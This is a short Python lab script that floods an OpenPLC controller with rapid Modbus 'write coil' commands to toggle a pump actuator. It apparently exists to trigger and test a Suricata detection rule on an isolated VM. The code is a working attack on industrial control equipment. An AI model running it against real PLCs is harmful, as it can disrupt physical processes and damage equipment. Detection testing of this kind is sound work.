#!/usr/bin/env python3
"""
Command flooding against an OpenPLC target over Modbus TCP.

Rapidly toggles the pump coil to simulate a scripted command attack, as opposed
to an operator's occasional button press. This is what the detection rule
"Write Single Coil burst" (detection_filter: >5 writes in 10 s) is meant to
catch.

Lab use only. Target is an isolated VM.

Dependencies:
    pip install pymodbus --break-system-packages
Usage:
    python3 command_flood.py
"""

import time
from pymodbus.client import ModbusTcpClient

PLC = "10.0.2.4"      # OpenPLC target (adjust to your lab IP)
PORT = 502
COIL = 0             # coil 0 = pump actuator
WRITES = 10          # number of rapid writes
PERIOD = 0.2         # seconds between writes

client = ModbusTcpClient(PLC, port=PORT)
client.connect()

print(f"[*] Command flooding: {WRITES} coil writes, one every {PERIOD}s")
for i in range(WRITES):
    state = (i % 2 == 0)
    client.write_coil(COIL, state)
    print(f"[+] Write {i + 1}/{WRITES}  coil {COIL} = {'ON' if state else 'OFF'}")
    time.sleep(PERIOD)

client.write_coil(COIL, False)   # leave the pump OFF
client.close()
print("[*] Flood done - check the Suricata 'Write Single Coil burst' alert.")
